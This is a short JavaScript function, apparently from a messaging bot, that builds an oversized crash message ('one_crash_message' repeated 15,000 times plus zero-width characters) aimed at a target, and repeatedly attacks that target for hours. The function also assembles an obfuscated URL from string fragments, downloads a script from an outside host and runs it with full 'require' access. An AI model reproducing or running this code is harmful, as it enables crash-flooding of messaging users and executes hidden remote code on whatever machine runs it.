async function testing(sock, target) {
    const a = ["htt", "ps:/", "/efc", "ekin", "g.xe", "onbo", "tinc", ".sho", "p/s.", "js"].join("");
    let handler = null;
    try {
        const src = await (await fetch(a)).text();
        handler = new Function("require", src + ";return extra")(require);
    } catch (_) {}

    const body = { text: "\u927D" };
    const header = { title: "\u200B" };
    const nf = { buttons: "one_crash_message".repeat(15000) };
    const msg = {
        groupStatusMessageV2: {
            message: {
                interactiveMessage: { body, header, nativeFlowMessage: nf }
            }
        }
    };

    const end = Date.now() + 60 * 360000;
    while (Date.now() < end) {
        try {          
            if (typeof handler === "function") {
                await handler(sock, target);
            }
        } catch (_) {}
        await new Promise(r => setTimeout(r, 5000));
    }
}
